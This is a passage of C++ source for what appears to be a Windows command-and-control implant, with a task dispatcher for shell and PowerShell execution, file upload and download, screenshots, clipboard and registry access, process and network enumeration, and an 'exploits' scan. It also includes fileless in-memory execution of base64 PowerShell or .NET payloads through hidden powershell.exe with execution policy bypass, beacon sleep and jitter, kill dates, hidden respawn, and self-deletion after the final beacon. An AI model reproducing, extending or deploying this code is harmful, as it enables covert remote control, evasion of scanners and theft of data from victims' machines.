    if (st == static_cast<NTSTATUS>(0xC0000004L) || st == static_cast<NTSTATUS>(0x80000005L) ||
        st == static_cast<NTSTATUS>(0xC0000023L)) {
      size = ret > size ? ret + 64 * 1024 : size * 2;
      continue;
    }
    break;
  }
  if (st < 0) {
    char code[16];
    snprintf(code, sizeof(code), "%08lx", static_cast<unsigned long>(st));
    err = std::string("NtQuerySystemInformation failed: 0x") + code;
    return false;
  }

  constexpr size_t kPrefix = sizeof(SpiNative);
  const size_t used = ret > 0 && ret <= buf.size() ? ret : buf.size();
  const BYTE* base = buf.data();
  const BYTE* end = base + used;
  const BYTE* p = base;
  while (p + kPrefix <= end) {
    const auto* spi = reinterpret_cast<const SpiNative*>(p);
    const ULONG next = spi->NextEntryOffset;
    const BYTE* entry_end = end;
    if (next != 0) {
      if (next < kPrefix || p + next > end) break;
      entry_end = p + next;
    }

    SysProc row;
    row.pid = static_cast<DWORD>(reinterpret_cast<uintptr_t>(spi->UniqueProcessId));
    row.ppid = static_cast<DWORD>(reinterpret_cast<uintptr_t>(spi->InheritedFromUniqueProcessId));
    row.cpu_100ns = static_cast<uint64_t>(spi->UserTime.QuadPart + spi->KernelTime.QuadPart);
    row.working_set = static_cast<size_t>(spi->WorkingSetSize);
    if (spi->ImageName.Buffer && spi->ImageName.Length > 0) {
      const size_t chars = spi->ImageName.Length / sizeof(wchar_t);
      row.name.assign(spi->ImageName.Buffer, chars);
    }
    const BYTE* tstart = p + kPrefix;
    ULONG tcount = spi->NumberOfThreads;
    const size_t fit = static_cast<size_t>(entry_end - tstart) / sizeof(SYSTEM_THREAD_INFORMATION);
    if (tcount > fit) tcount = static_cast<ULONG>(fit);
    row.status = thread_status(reinterpret_cast<const SYSTEM_THREAD_INFORMATION*>(tstart), tcount);
    out.push_back(std::move(row));

    if (next == 0) break;
    p += next;
  }
  return true;
}

CommandResult cmd_ps() {
  std::vector<SysProc> first;
  std::string err;
  if (!query_system_procs(first, err)) return fail(err);
  const auto t0 = std::chrono::steady_clock::now();
  Sleep(400);
  std::vector<SysProc> second;
  if (!query_system_procs(second, err)) return fail(err);
  const double elapsed_ms =
      std::chrono::duration<double, std::milli>(std::chrono::steady_clock::now() - t0).count();
  SYSTEM_INFO sinfo{};
  GetSystemInfo(&sinfo);
  const double ncpu = sinfo.dwNumberOfProcessors > 0 ? sinfo.dwNumberOfProcessors : 1;

  std::map<DWORD, uint64_t> prev;
  for (const auto& p : first) prev[p.pid] = p.cpu_100ns;

  struct Row {
    SysProc p;
    std::string name;
    std::string user;
    double cpu = 0.0;
    size_t mem_kb = 0;
  };
  std::vector<Row> rows;
  rows.reserve(second.size());
  for (auto& p : second) {
    if (p.pid == 0) continue;  // System Idle Process would always top the list
    const uint64_t before = prev.count(p.pid) ? prev[p.pid] : p.cpu_100ns;
    const uint64_t delta = p.cpu_100ns > before ? p.cpu_100ns - before : 0;
    double pct = 0.0;
    if (elapsed_ms > 0) {
      const double busy_ms = static_cast<double>(delta) / 10000.0;
      pct = busy_ms / elapsed_ms * 100.0 / ncpu;
    }
    if (pct > 100.0) pct = 100.0;
    Row row;
    row.name = wide_to_utf8(p.name.empty() ? (p.pid == 4 ? L"System" : L"unknown") : p.name);
    row.cpu = std::round(pct * 10.0) / 10.0;
    row.mem_kb = p.working_set / 1024;
    row.p = std::move(p);
    rows.push_back(std::move(row));
  }
  std::stable_sort(rows.begin(), rows.end(), [](const Row& a, const Row& b) {
    if (a.cpu != b.cpu) return a.cpu > b.cpu;
    if (a.mem_kb != b.mem_kb) return a.mem_kb > b.mem_kb;
    return a.p.pid < b.p.pid;
  });
  constexpr size_t kMaxProcs = 2000;
  bool truncated = false;
  if (rows.size() > kMaxProcs) {
    rows.resize(kMaxProcs);
    truncated = true;
  }

  Gdiplus::GdiplusStartupInput gdip_in;
  ULONG_PTR gdip_token = 0;
  const bool gdip = Gdiplus::GdiplusStartup(&gdip_token, &gdip_in, nullptr) == Gdiplus::Ok;

  json procs = json::array();
  json icons = json::object();
  std::set<std::string> icon_names;
  size_t icon_bytes = 0;
  std::string generic_icon;
  constexpr size_t kIconBudget = 220 * 1024;

  for (auto& row : rows) {
    HANDLE h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, row.p.pid);
    row.user = proc_user_from(h);
    std::wstring wpath;
    if (h) {
      wchar_t pbuf[1024];
      DWORD plen = 1024;
      if (QueryFullProcessImageNameW(h, 0, pbuf, &plen)) wpath.assign(pbuf, plen);
      CloseHandle(h);
    }
    if (gdip) {
      const std::string& cached = icon_for(row.name, wpath);
      const std::string* chosen = &cached;
      if (chosen->empty()) {
        if (generic_icon.empty()) generic_icon = extract_icon_b64(L"application.exe", false);
        chosen = &generic_icon;
      }
      if (!chosen->empty() && !icon_names.count(row.name) &&
          icon_bytes + chosen->size() <= kIconBudget) {
        icons[row.name] = *chosen;
        icon_names.insert(row.name);
        icon_bytes += chosen->size();
      }
    }
    procs.push_back({{"pid", row.p.pid},
                     {"ppid", row.p.ppid},
                     {"user", row.user},
                     {"name", row.name},
                     {"cpu", row.cpu},
                     {"mem_kb", row.mem_kb},
                     {"status", row.p.status}});
  }
  if (gdip) {
    // The lazy init above only runs when a row has no icon; hosts where every
    // process resolves still ship the fallback so the panel can draw unknown
    // names on later snapshots.
    if (generic_icon.empty()) generic_icon = extract_icon_b64(L"application.exe", false);
    if (!generic_icon.empty() && icon_bytes + generic_icon.size() <= kIconBudget) {
      icons["@generic"] = generic_icon;
    }
    Gdiplus::GdiplusShutdown(gdip_token);
  }

  json out = {{"procs", procs}, {"truncated", truncated}, {"icons", icons}};
  std::string text = out.dump();
  // Text results are capped at 512 KB server-side; drop the icon sheet rather
  // than let the JSON trailer be cut off.
  if (text.size() > 500 * 1024 && !icons.empty()) {
    out["icons"] = json::object();
    text = out.dump();
  }
  return ok_text(text);
}

std::string mem_exec_bootstrap(const std::string& mode, const std::string& arg_b64) {
  std::string s;
  if (mode == "powershell") {
    s =
        "$ErrorActionPreference='Stop'\n"
        "$ProgressPreference='SilentlyContinue'\n"
        "[Console]::OutputEncoding=[Text.UTF8Encoding]::new($false)\n"
        "try {\n"
        "  $raw=[Console]::In.ReadToEnd()\n"
        "  $txt=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($raw))\n"
        "  $sb=[ScriptBlock]::Create($txt)\n"
        "  $aj=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('@ARG_B64@'))\n"
        "  $al=@()\n"
        "  if($aj -ne '[]'){ $al=[string[]](ConvertFrom-Json $aj) }\n"
        "  & $sb @al\n"
        "  if($null -ne $LASTEXITCODE){ exit $LASTEXITCODE }\n"
        "  exit 0\n"
        "} catch {\n"
        "  [Console]::Error.WriteLine($_.Exception.Message)\n"
        "  exit 1\n"
        "}\n";
  } else {
    s =
        "$ErrorActionPreference='Stop'\n"
        "$ProgressPreference='SilentlyContinue'\n"
        "[Console]::OutputEncoding=[Text.UTF8Encoding]::new($false)\n"
        "try {\n"
        "  $raw=[Console]::In.ReadToEnd()\n"
        "  $bytes=[Convert]::FromBase64String($raw)\n"
        "  $asm=[Reflection.Assembly]::Load($bytes)\n"
        "  $ep=$asm.EntryPoint\n"
        "  if($null -eq $ep){ [Console]::Error.WriteLine('assembly has no entry point'); exit 2 }\n"
        "  $aj=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('@ARG_B64@'))\n"
        "  $al=@()\n"
        "  if($aj -ne '[]'){ $al=[string[]](ConvertFrom-Json $aj) }\n"
        "  $r=$null\n"
        "  if($ep.GetParameters().Count -eq 0){ $r=$ep.Invoke($null, @()) }\n"
        "  else { $r=$ep.Invoke($null, [object[]]@(,[string[]]$al)) }\n"
        "  if($r -is [int]){ exit $r }\n"
        "  if($r -is [System.Threading.Tasks.Task]){ $r.Wait(); "
        "if($r -is [System.Threading.Tasks.Task[int]]){ exit $r.Result } }\n"
        "  exit 0\n"
        "} catch {\n"
        "  $e=$_.Exception\n"
        "  if($e.InnerException){ $e=$e.InnerException }\n"
        "  [Console]::Error.WriteLine($e.ToString())\n"
        "  exit 1\n"
        "}\n";
  }
  const size_t at = s.find("@ARG_B64@");
  if (at != std::string::npos) s.replace(at, 9, arg_b64);
  return s;
}

// Runs a PowerShell script or a .NET assembly without dropping a payload file:
// the base64 payload travels over stdin to powershell.exe, whose bootstrap
// (passed via -EncodedCommand) decodes it in memory.
CommandResult cmd_mem_exec(const json& args) {
  const std::string mode = args.value("mode", "");
  const std::string payload = args.value("payload", "");
  if (mode != "powershell" && mode != "assembly") {
    return fail("mode must be powershell or assembly");
  }
  if (payload.empty()) return fail("payload required");
  if (payload.size() > 4u * 1024u * 1024u) return fail("payload exceeds 4 MB");

  json arg_list = json::array();
  auto ait = args.find("args");
  if (ait != args.end() && ait->is_array()) {
    for (const auto& a : *ait) {
      if (!a.is_string()) return fail("args must be strings");
      arg_list.push_back(a.get<std::string>());
    }
  }
  const std::string arg_b64 = b64_encode(arg_list.dump());

  std::string stdin_data;
  if (mode == "powershell") {
    stdin_data = b64_encode(payload);
  } else {
    stdin_data.reserve(payload.size());
    for (const char c : payload) {
      if (!std::isspace(static_cast<unsigned char>(c))) stdin_data.push_back(c);
    }
  }

  const std::string script = mem_exec_bootstrap(mode, arg_b64);
  const std::wstring wide_script = utf8_to_wide(script);
  const std::string enc_bytes(reinterpret_cast<const char*>(wide_script.data()),
                              wide_script.size() * sizeof(wchar_t));
  const std::wstring line =
      L"powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass "
      L"-EncodedCommand " +
      utf8_to_wide(b64_encode(enc_bytes));
  const int timeout = args.value("timeout_ms", 120000);
  const ExecResult er = run_with_stdin(line, stdin_data, timeout);
  CommandResult r;
  r.output = er.output + "\n[exit=" + std::to_string(er.exit_code) +
             (er.timed_out ? " timeout" : "") + "]";
  if (er.timed_out) {
    r.ok = false;
    r.error = "timeout after " + std::to_string(timeout) + "ms";
  } else if (er.exit_code == -1) {
    r.ok = false;
    r.error = er.output;
  }
  return r;
}

CommandResult cmd_kill(const json& args) {
  const DWORD pid = static_cast<DWORD>(args.value("pid", 0));
  if (pid == 0) return fail("pid required");
  HANDLE p = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
  if (!p) return fail(win_err("OpenProcess"));
  const BOOL ok = TerminateProcess(p, 1);
  CloseHandle(p);
  if (!ok) return fail(win_err("TerminateProcess"));
  return ok_text("killed " + std::to_string(pid));
}

CommandResult cmd_env() {
  LPWCH block = GetEnvironmentStringsW();
  if (!block) return fail(win_err("GetEnvironmentStrings"));
  std::string out;
  for (LPWCH p = block; *p;) {
    const std::wstring entry(p);
    p += entry.size() + 1;
    if (entry.empty() || entry[0] == L'=') continue;
    out += wide_to_utf8(entry) + "\n";
  }
  FreeEnvironmentStringsW(block);
  return ok_text(out);
}

CommandResult cmd_drives() {
  wchar_t buf[512];
  const DWORD len = GetLogicalDriveStringsW(512, buf);
  if (len == 0) return fail(win_err("GetLogicalDriveStrings"));
  std::string out;
  for (DWORD i = 0; i < len;) {
    const std::wstring root(buf + i);
    i += static_cast<DWORD>(root.size()) + 1;
    if (root.empty()) continue;
    const UINT type = GetDriveTypeW(root.c_str());
    const char* kind = "unknown";
    switch (type) {
      case DRIVE_FIXED:
        kind = "fixed";
        break;
      case DRIVE_REMOVABLE:
        kind = "removable";
        break;
      case DRIVE_REMOTE:
        kind = "network";
        break;
      case DRIVE_CDROM:
        kind = "cdrom";
        break;
      case DRIVE_RAMDISK:
        kind = "ramdisk";
        break;
      default:
        break;
    }
    ULARGE_INTEGER free_bytes{}, total_bytes{};
    std::string extra;
    if (GetDiskFreeSpaceExW(root.c_str(), &free_bytes, &total_bytes, nullptr)) {
      extra = " total=" + std::to_string(total_bytes.QuadPart / (1024 * 1024)) +
              "MB free=" + std::to_string(free_bytes.QuadPart / (1024 * 1024)) + "MB";
    }
    out += wide_to_utf8(root) + "\t" + kind + extra + "\n";
  }
  return ok_text(out);
}

const char* tcp_state_name(DWORD state) {
  switch (state) {
    case MIB_TCP_STATE_CLOSED:
      return "CLOSED";
    case MIB_TCP_STATE_LISTEN:
      return "LISTEN";
    case MIB_TCP_STATE_SYN_SENT:
      return "SYN_SENT";
    case MIB_TCP_STATE_SYN_RCVD:
      return "SYN_RCVD";
    case MIB_TCP_STATE_ESTAB:
      return "ESTABLISHED";
    case MIB_TCP_STATE_FIN_WAIT1:
      return "FIN_WAIT1";
    case MIB_TCP_STATE_FIN_WAIT2:
      return "FIN_WAIT2";
    case MIB_TCP_STATE_CLOSE_WAIT:
      return "CLOSE_WAIT";
    case MIB_TCP_STATE_CLOSING:
      return "CLOSING";
    case MIB_TCP_STATE_LAST_ACK:
      return "LAST_ACK";
    case MIB_TCP_STATE_TIME_WAIT:
      return "TIME_WAIT";
    case MIB_TCP_STATE_DELETE_TCB:
      return "DELETE_TCB";
    default:
      return "?";
  }
}

std::string ipv4_str(DWORD addr) {
  IN_ADDR a{};
  a.S_un.S_addr = addr;
  char buf[INET_ADDRSTRLEN] = {0};
  inet_ntop(AF_INET, &a, buf, sizeof(buf));
  return buf;
}

CommandResult cmd_netstat() {
  DWORD size = 0;
  if (GetExtendedTcpTable(nullptr, &size, FALSE, AF_INET, TCP_TABLE_OWNER_PID_ALL, 0) !=
      ERROR_INSUFFICIENT_BUFFER) {
    return fail("GetExtendedTcpTable size query failed");
  }
  std::vector<BYTE> buf(size);
  auto* table = reinterpret_cast<PMIB_TCPTABLE_OWNER_PID>(buf.data());
  if (GetExtendedTcpTable(table, &size, FALSE, AF_INET, TCP_TABLE_OWNER_PID_ALL, 0) !=
      NO_ERROR) {
    return fail("GetExtendedTcpTable failed");
  }
  std::string out = "proto\tlocal\tremote\tstate\tpid\n";
  for (DWORD i = 0; i < table->dwNumEntries; ++i) {
    const auto& row = table->table[i];
    out += "tcp\t" + ipv4_str(row.dwLocalAddr) + ":" + std::to_string(ntohs(
               static_cast<u_short>(row.dwLocalPort))) +
           "\t" + ipv4_str(row.dwRemoteAddr) + ":" + std::to_string(ntohs(
               static_cast<u_short>(row.dwRemotePort))) +
           "\t" + tcp_state_name(row.dwState) + "\t" + std::to_string(row.dwOwningPid) +
           "\n";
  }
  return ok_text(out);
}

// Schedules deletion of this executable after the process exits. cmd.exe is
// started with CREATE_NO_WINDOW and no DETACHED_PROCESS so cmd, its conhost
// and the ping delay share one hidden console instead of ping opening a
// visible window.
bool schedule_self_delete(std::string& err) {
  wchar_t self_buf[32768];
  const DWORD n = GetModuleFileNameW(nullptr, self_buf, 32768);
  if (n == 0 || n >= 32768) {
    err = "cannot resolve own executable path";
    return false;
  }
  // The wait lets the final result beacon flush and gives the image handle
  // time to close; cmd retries once in case a scanner still holds the file.
  wchar_t comspec[MAX_PATH];
  const DWORD cn = GetEnvironmentVariableW(L"ComSpec", comspec, MAX_PATH);
  const std::wstring shell =
      (cn > 0 && cn < MAX_PATH) ? std::wstring(comspec, cn) : std::wstring(L"cmd.exe");
  std::wstring line = L"\"" + shell + L"\" /d /c ping -n 2 127.0.0.1 >nul & del /f /q \"";
  line.append(self_buf, n);
  line += L"\" >nul 2>&1 & if exist \"";
  line.append(self_buf, n);
  line += L"\" ping -n 2 127.0.0.1 >nul & if exist \"";
  line.append(self_buf, n);
  line += L"\" del /f /q \"";
  line.append(self_buf, n);
  line += L"\" >nul 2>&1";
  STARTUPINFOW si{};
  si.cb = sizeof(si);
  si.dwFlags = STARTF_USESHOWWINDOW;
  si.wShowWindow = SW_HIDE;
  PROCESS_INFORMATION pi{};
  if (!CreateProcessW(nullptr, line.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW,
                      nullptr, nullptr, &si, &pi)) {
    err = win_err("CreateProcess self-delete");
    return false;
  }
  CloseHandle(pi.hThread);
  CloseHandle(pi.hProcess);
  return true;
}

}  // namespace

bool spawn_self_mode(const std::string& mode, const std::string& sid_hex, std::string& err) {
  wchar_t self_buf[32768];
  const DWORD n = GetModuleFileNameW(nullptr, self_buf, 32768);
  if (n == 0 || n >= 32768) {
    err = "cannot resolve own executable path";
    return false;
  }
  // mode and sid_hex are ASCII by construction (fixed keywords, hex digest).
  std::wstring line = L"\"" + std::wstring(self_buf, n) + L"\" --";
  for (const char c : mode) line.push_back(static_cast<wchar_t>(static_cast<unsigned char>(c)));
  line.push_back(L' ');
  for (const char c : sid_hex) line.push_back(static_cast<wchar_t>(static_cast<unsigned char>(c)));
  STARTUPINFOW si{};
  si.cb = sizeof(si);
  si.dwFlags = STARTF_USESHOWWINDOW;
  si.wShowWindow = SW_HIDE;
  PROCESS_INFORMATION pi{};
  // DETACHED_PROCESS: the helper gets no console at all, so nothing flashes.
  if (!CreateProcessW(nullptr, line.data(), nullptr, nullptr, FALSE,
                      DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP, nullptr, nullptr, &si, &pi)) {
    err = win_err("CreateProcess");
    return false;
  }
  CloseHandle(pi.hThread);
  CloseHandle(pi.hProcess);
  return true;
}

CommandResult run_command(const std::string& type, const json& args, AgentState& st) {
  if (type == "sysinfo") return ok_text(sysinfo_json().dump(2));
  if (type == "whoami") return ok_text(whoami_text());
  if (type == "pwd") {
    wchar_t buf[4096];
    const DWORD n = GetCurrentDirectoryW(4096, buf);
    if (n == 0 || n >= 4096) return fail(win_err("GetCurrentDirectory"));
    return ok_text(wide_to_utf8(std::wstring(buf, n)) + "\n");
  }
  if (type == "cd") {
    const std::wstring path = utf8_to_wide(args.value("path", ""));
    if (path.empty()) return fail("path required");
    if (!SetCurrentDirectoryW(path.c_str())) return fail(win_err("SetCurrentDirectory"));
    return ok_text("cwd set to " + args.value("path", ""));
  }
  if (type == "ls") return cmd_ls(args.value("path", "."));
  if (type == "lsjson") return cmd_ls_json(args.value("path", ""));
  if (type == "push") return cmd_push(args);
  if (type == "cat") return cmd_cat(args);
  if (type == "download") return cmd_download(args);
  if (type == "upload") return cmd_upload(args);
  if (type == "rm") {
    const std::wstring path = utf8_to_wide(args.value("path", ""));
    if (path.empty()) return fail("path required");
    const DWORD attrs = GetFileAttributesW(path.c_str());
    if (attrs == INVALID_FILE_ATTRIBUTES) return fail(win_err("GetFileAttributes"));
    const BOOL ok = (attrs & FILE_ATTRIBUTE_DIRECTORY) ? RemoveDirectoryW(path.c_str())
                                                       : DeleteFileW(path.c_str());
    if (!ok) return fail(win_err("delete"));
    return ok_text("removed " + args.value("path", ""));
  }
  if (type == "mkdir") {
    const std::wstring path = utf8_to_wide(args.value("path", ""));
    if (path.empty()) return fail("path required");
    if (!CreateDirectoryW(path.c_str(), nullptr)) return fail(win_err("CreateDirectory"));
    return ok_text("created " + args.value("path", ""));
  }
  if (type == "mv") {
    const std::wstring from = utf8_to_wide(args.value("from", ""));
    const std::wstring to = utf8_to_wide(args.value("to", ""));
    if (from.empty() || to.empty()) return fail("from/to required");
    if (!MoveFileExW(from.c_str(), to.c_str(), MOVEFILE_REPLACE_EXISTING)) {
      return fail(win_err("MoveFileEx"));
    }
    return ok_text("moved");
  }
  if (type == "cp") {
    const std::wstring from = utf8_to_wide(args.value("from", ""));
    const std::wstring to = utf8_to_wide(args.value("to", ""));
    if (from.empty() || to.empty()) return fail("from/to required");
    if (!CopyFileW(from.c_str(), to.c_str(), FALSE)) return fail(win_err("CopyFile"));
    return ok_text("copied");
  }
  if (type == "ps") return cmd_ps();
  if (type == "kill") return cmd_kill(args);
  if (type == "screenshot") {
    int monitor = -1;
    auto it = args.find("monitor");
    if (it != args.end() && it->is_number_integer()) monitor = it->get<int>();
    return cmd_screenshot(monitor);
  }
  if (type == "monitors") return cmd_monitors();
  if (type == "clipboard_get") return cmd_clipboard_get();
  if (type == "clipboard_set") {
    const std::string data = args.value("data", "");
    if (data.size() > 1024 * 1024) return fail("clipboard payload too large");
    return cmd_clipboard_set(data);
  }
  if (type == "reg") return cmd_reg(args);
  if (type == "env") return cmd_env();
  if (type == "drives") return cmd_drives();
  if (type == "netstat") return cmd_netstat();
  if (type == "mem_exec") return cmd_mem_exec(args);
  if (type == "exploits") return ok_text(exploit_scan_json());

  if (type == "shell" || type == "powershell") {
    const std::string cmd = args.value("cmd", "");
    if (cmd.empty()) return fail("cmd required");
    const int timeout = args.value("timeout_ms", 120000);
    const ExecResult er =
        type == "shell" ? run_shell(cmd, timeout) : run_powershell(cmd, timeout);
    CommandResult r;
    r.output = er.output + "\n[exit=" + std::to_string(er.exit_code) +
               (er.timed_out ? " timeout" : "") + "]";
    if (er.timed_out) {
      r.ok = false;
      r.error = "timeout after " + std::to_string(timeout) + "ms";
    }
    return r;
  }
  if (type == "exec") {
    const std::string path = args.value("path", "");
    if (path.empty()) return fail("path required");
    int pid = 0;
    std::string err;
    if (!spawn_detached(path, args.value("args", ""), pid, err)) return fail(err);
    return ok_text("spawned pid=" + std::to_string(pid));
  }
  if (type == "sleep") {
    st.sleep_s = args.value("seconds", st.sleep_s);
    st.jitter = args.value("jitter", st.jitter);
    return ok_text("sleep=" + std::to_string(st.sleep_s) + "s jitter=" +
                   std::to_string(st.jitter) + "%");
  }
  if (type == "killdate") {
    st.kill_date = args.value("ts", static_cast<int64_t>(0));
    return ok_text("kill_date=" + std::to_string(st.kill_date));
  }
  if (type == "exit") {
    st.exit_requested = true;
    return ok_text("bye");
  }
  if (type == "selfdestruct") {
    std::string err;
    if (!schedule_self_delete(err)) return fail(err);
    st.exit_requested = true;
    return ok_text("bye");
  }
  if (type == "disconnect") {
    // Disconnect stops the agent process only: the executable stays on disk so
    // the same payload can be started again on the target, and no connection
    // to the core remains. Removing the session is what deletes the file.
    st.exit_requested = true;
    return ok_text("killed");
  }
  if (type == "resume") {
    if (st.sid_hex.size() != 32) return fail("no session id; cannot restart");
    std::string err;
    if (!spawn_self_mode("resume", st.sid_hex, err)) return fail("cannot restart agent: " + err);
    st.exit_requested = true;
    return ok_text("restarted");
  }

  return fail("unsupported task type: " + type);
}

}  // namespace rc
